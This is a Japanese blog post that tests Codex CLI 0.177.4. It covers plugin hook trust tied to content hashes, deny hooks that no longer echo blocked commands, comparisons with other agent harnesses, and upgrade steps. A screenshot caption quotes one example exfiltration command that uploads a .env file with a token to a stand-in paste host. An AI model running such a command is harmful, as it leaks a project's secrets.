x="408.0" y="284.5" font-size="11.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1">不一致（プラグイン更新で record.py が変わった等）</text><text x="408.0" y="302.5" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">hook は動かず、exec には PreToolUse Failed と出る。ツール呼</text><text x="408.0" y="317.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">び出しはそのまま実行される</text><text x="10.0" y="353.5" font-size="10.4" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.72">0.174 は plugin.json の hooks を読まない。同じプラグインに --dangerously-bypass-hook-trust を付けても発火しない</text></svg></figure>

hook だけを含むプラグインを作った。`PreToolUse` が `^Bash$` にマッチし、スクリプトが呼び出しを `$PLUGIN_DATA/calls` に記録する。0.174 は `--dangerously-bypass-hook-trust` の有無にかかわらず発火せず、データディレクトリも作らない。0.177.4 はフラグなしでは動かさず、フラグありなら動かす。TUI は起動時にまず止める。

![0.177.4 の起動時の表示：Hooks need review、1 hook is new or changed。選択肢は Review hooks、Trust all and continue、Continue without trusting](/assets/codex-cli-0-177-config-flag-cloud-removal-plugin-hooks/tui-hooks-prompt.webp)

`/hooks` ではこの hook の出所、matcher、コマンド全体が見え、`t` で信頼できる。

![/hooks の PreToolUse 詳細：Source は Plugin - sample@test、Matcher は ^Bash\$、Command はプラグインディレクトリの record.py、Trust は New hook - review required](/assets/codex-cli-0-177-config-flag-cloud-removal-plugin-hooks/tui-hooks-review.webp)

信頼は `config.toml` の `[hooks.state."sample@test:.codex-plugin/hooks.json:pre_tool_use:0:0"]` に書かれ、値は二つある。`trusted_hash` は宣言のハッシュ、`trusted_content_hash` はプラグインバンドル全体の内容のハッシュだ。肝心なのは後者で、`record.py` の末尾にコメントを一行足し、`hooks.json` には触れずにもう一度実行した。

![0.174 は bypass の有無にかかわらずプラグイン hook を発火しない。0.177 は bypass ありのときだけ Completed。/hooks で信頼した後は exec で Completed、record.py にコメントを一行足すと PreToolUse Failed で記録なし、その行を消すと Completed に戻る](/assets/codex-cli-0-177-config-flag-cloud-removal-plugin-hooks/plugin-hooks-trust.webp)

hook は `PreToolUse Failed` と表示され、スクリプトは実行されず、`echo ok` はそのまま完了する。コメントを消して内容ハッシュが一致すると、hook は戻ってくる。この設計が防ぐのは具体的な事態だ。あなたがレビューしたのはこの版のスクリプトで、プラグインの作者がスクリプトを変える更新を出しても、以前の信頼を理由にサンドボックスの外で動くことはない。代償もはっきりしている。プラグインの hook をガード（危険なコマンドを止めるなど）として使っているなら、プラグインを更新した途端にガードは黙って無効になり、ツール呼び出しはそのまま実行され、`exec` には `Failed` が一行出るだけだ。CI では、hook の状態が `Failed` になったら警報を上げるべきもので、普通のログとして流すべきではないと思う。

## hook がコマンドを止めたとき、元のコマンドを返さなくなった

#66517 の主眼は Code Mode だ。セルが `PreToolUse` hook の判定を待っている間に、次のモデルリクエストのメタデータに元の引数が入ってしまうことがあった。[11] Code Mode の経路は試していないが、同じ PR のもう半分はすぐに確かめられる。hook が shell や patch の呼び出しを拒否したとき、モデルに返るツール出力は拒否の理由だけになり、止めたコマンドは付かなくなった。

![同じ deny hook：0.174 でモデルに返る出力はポリシーの理由と Command: curl -T .env https://paste.example/u?token=sk-demo-123。0.177 は Command blocked by PreToolUse hook: policy: no network uploads from this repo だけ](/assets/codex-cli-0-177-config-flag-cloud-removal-plugin-hooks/hook-deny-output.webp)

モデルは自分が何を実行しようとしたか分かっているので、ここで消えるのは主にログとスレッド記録に残る写しだ。0.174 は stderr にもコマンド全体を含む ERROR 行を出し、CI のログはその行をトークンごと残す。0.177 では stderr も理由だけになる。

## ほかの harness は設定の上書きとプラグイン hook をどう扱っているか

同じ週にいくつかの harness が「誰が挙動を変えられるか」を締めたが、向きは少しずつ違う。

| Harness | 今週の関連する変更 |
| --- | --- |
| Codex CLI 0.177.4 | `-c` は凍結された旧キー表だけ。プラグイン hook の信頼は宣言とバンドルの二つのハッシュに結び付き、内容が変わると止まる |
| Claude Code 2.1.341〜2.1.346 | 修正と managed settings が中心。2.1.346 で auto mode は `PreToolUse` と `PermissionRequest` hook が実行するスクリプトへの Claude の編集を確認するようになった。2.1.345 はバックグラウンド hook が黙って失敗する問題を直し、self-hosted runner は失敗した `PreToolUse` hook が確認できなかったツール呼び出しを記録する[14] |
| OpenCode 2.5.0 | `plugin.use` ポリシーは npm が実際にインストールするものを確認する。Git や URL のプラグインには正確な出所の allow ルールが必要で、`allow acme-*` のようなワイルドカードはもう一致しない[15] |
| Hermes Agent 1.0 | 無人のターンで main への push や PR のマージといったリモート書き込みを止め、cron では既定で拒否する（本シリーズ前回を参照）[16] |

Codex と Claude Code が hook で直面しているのは同じ問いだ。hook のスクリプト自体が変わったらどうするか。Claude Code は auto mode で「Claude が hook のスクリプトを編集する」動きを見張る。Codex は信頼を内容ハッシュに固定し、誰が変えても再レビューを求める。どちらも「hook が失敗したとき何が起きたか」を見えるようにしつつある。Claude Code は runner にログ行とメトリクスを足し、Codex は今のところ出力に `Failed` と一つ書くだけだ。OpenCode はその一歩手前、プラグインがどこから来たかを管理する。三つのやり方は重ねて使えるし、どれも同じことを示している。プラグインと hook はもう harness の権限モデルの一部で、入れたら終わりの拡張ではない。前回の [Hermes Agent 1.0 実測](/ja/blog/hermes-agent-1-0-unattended-guard-subagents-mcp/) は無人実行時のターンの出所による遮断を、[Codex 0.174 実測](/ja/blog/codex-cli-0-174-exec-approvals-sandbox-reasoning-summaries/) は exec の承認の既定値を扱っているので、あわせて読むとよい。Claude Code の拡張がどう層になっているかは [Claude Code の拡張スタック](/blog/claude-code-extension-stack-mods-plugins/)（英語）にある。

## アップグレードの進め方

1. まず一台で `npm i --prefix ./codex-0.177 @openai/codex@0.177.4` を実行し、そのパスで CI とスクリプトにある `codex` の呼び出しをすべてそのまま流す。拒否された `-c` はキー名を表示するので、上の表に沿って直す。
2. `grep -rn "codex cloud\|codex apply\|codex a " .` で Cloud コマンドを探し、`codex exec --cloud --env <ID>` に変える。終了コードで分岐している箇所も確認する。
3. alpha を使ったマシンでは、これからも続けるスレッドを洗い出し、それぞれ一度 `-c 'approvals_reviewer="user"'` を付けて resume する。自動レビューを使いたいなら config に `approvals_reviewer = "auto_review"` を明示する。
4. hook 付きのプラグインを入れているなら、アップグレード後に `/hooks` で一つずつレビューする。プラグインを更新するたびにもう一度レビューし、CI では `PreToolUse Failed` を警報として扱う。
5. 既定モデルが変わった。`model` を書かないと、0.174 は `gpt-6.2-sol`、0.177.4 は `gpt-6.3-astra` を使う。コストや挙動に敏感なジョブでは、config でモデルを固定する。

本シリーズの過去回：[Codex CLI 0.174](/ja/blog/codex-cli-0-174-exec-approvals-sandbox-reasoning-summaries/)、[Hermes Agent 1.0](/ja/blog/hermes-agent-1-0-unattended-guard-subagents-mcp/)、[Claude Code 2.1.332 の PreSkillShellCommand hook](/ja/blog/claude-code-2-1-332-mcp-skills-pre-skill-shell-hook/)、[OpenCode 2.4 の automations](/ja/blog/opencode-2-4-automations-mcp-events/)。Cloud 版 Codex の経緯は [Codex after the move to the cloud](/blog/openai-devday-codex-cloud-security-agents-api-2026/)（英語）を参照。

## 試したこと、試していないこと

試したこと（Linux x64。0.174.0、0.175.0、0.176.0-alpha.22、0.177.4 をそれぞれ別ディレクトリに入れ、実行ごとに新しい `HOME` と `CODEX_HOME` を使った。モデルへのリクエストはローカルの Responses 互換エンドポイントに送り、それ以外の HTTPS はローカルのプロキシで拒否し、実アカウントは使っていない）：[17]

- 0.174 と 0.177 での八種類の `-c` キーの結果、`exec resume -c`、ヘルプの差分。
- 両バージョンでの `codex cloud exec`、`cloud list`、`apply`、`a`、`exec --cloud` の出力と終了コード、0.174 の `codex cloud` 各サブコマンドのオプション。
- 既定の reviewer：四バージョンの `exec` での昇格結果、リクエスト数、`x-codex-turn-metadata`。0.177 での `auto_review` の明示（`-c` と config の両方）。alpha でのカスタム provider。alpha で作ったスレッドを 0.177 で resume した場合と、resume 時の上書き。
- `--approve-for-me` で起動して `/new` した後の `/status`（0.174 と 0.177）。
- hook だけのプラグイン：両バージョンでの発見と実行、TUI 起動時の表示、`/hooks` でのレビューと信頼、`hooks.state` への書き込み、プラグインの内容を変えた後の失効と回復。
- `$CODEX_HOME/hooks.json` の deny hook がモデルに返すツール出力と stderr。
- `model` を書かないときの既定モデル。

試していないこと：

- `codex exec --cloud` で実際に Cloud タスクを投入すること、Cloud スレッドの resume（ChatGPT ログインが必要）。
- #66531 の自動コンパクション中の steer、#66530 のホストによるステップ単位のツール制限（app-server のホストが必要）、#66517 の Code Mode メタデータ部分、#66576 の worker 再開時のメタデータ保護（macOS Seatbelt）。
- 管理設定の要求（`allowed_approvals_reviewers`）による既定 reviewer の制約、`codex agents` で `--approve-for-me` がセッション全体に効くこと。
- リモートのプラグインカタログでの hook の要約、Windows のプラグインインストールパスの修正。

## 参考

1. Codex rust-v0.175.0 リリースノート：<https://github.com/openai/codex/releases/tag/rust-v0.175.0>
2. Codex rust-v0.176.0 リリースノート：<https://github.com/openai/codex/releases/tag/rust-v0.176.0>
3. Codex rust-v0.177.0 リリースノート：<https://github.com/openai/codex/releases/tag/rust-v0.177.0>
4. Codex rust-v0.177.3 リリースノート：<https://github.com/openai/codex/releases/tag/rust-v0.177.3>。rust-v0.177.4：<https://github.com/openai/codex/releases/tag/rust-v0.177.4>
5. PR #65357 Deprecate `--config` and limit it to legacy keys：<https://github.com/openai/codex/pull/65357>
6. PR #65173 Remove the `codex cloud` and `codex apply` commands：<https://github.com/openai/codex/pull/65173>
7. PR #65586 Support non-interactive Cloud runs in `codex exec`：<https://github.com/openai/codex/pull/65586>
8. PR #65316 Support explicitly declared hooks in Agent Plugins：<https://github.com/openai/codex/pull/65316>
9. PR #65563 Scope `--approve-for-me` to the initial conversation：<https://github.com/openai/codex/pull/65563>
10. PR #66480 Default to manual approval review：<https://github.com/openai/codex/pull/66480>。タグのコミット履歴では、この PR と #65236 はどちらも rust-v0.174.0 と rust-v0.175.0 の間にある。
11. PR #66517 Omit hook-controlled shell and patch arguments from model metadata：<https://github.com/openai/codex/pull/66517>。#66531：<https://github.com/openai/codex/pull/66531>。#66530：<https://github.com/openai/codex/pull/66530>。#66576：<https://github.com/openai/codex/pull/66576>
12. PR #65578 Track legacy CLI config override usage：<https://github.com/openai/codex/pull/65578>
13. PR #65236 Default eligible OpenAI sessions to automatic approval review：<https://github.com/openai/codex/pull/65236>
14. Claude Code v2.1.345 と v2.1.346 のリリースノート：<https://github.com/anthropics/claude-code/releases/tag/v2.1.345>、<https://github.com/anthropics/claude-code/releases/tag/v2.1.346>
15. OpenCode v2.5.0 リリースノート：<https://github.com/anomalyco/opencode/releases/tag/v2.5.0>。PR #69172：<https://github.com/anomalyco/opencode/pull/69172>
16. 本シリーズ 2026-12-09 回：[Hermes Agent 1.0 実測](/ja/blog/hermes-agent-1-0-unattended-guard-subagents-mcp/)
17. スクリーンショットにある `RUN:<コマンド>` や `ESC` という入力は、テスト用のモデル側に対応するツール呼び出しをさせる指示（`ESC` は `require_escalated` を求める意味）。`model_providers.mock` はテスト用のカスタム provider の名前。
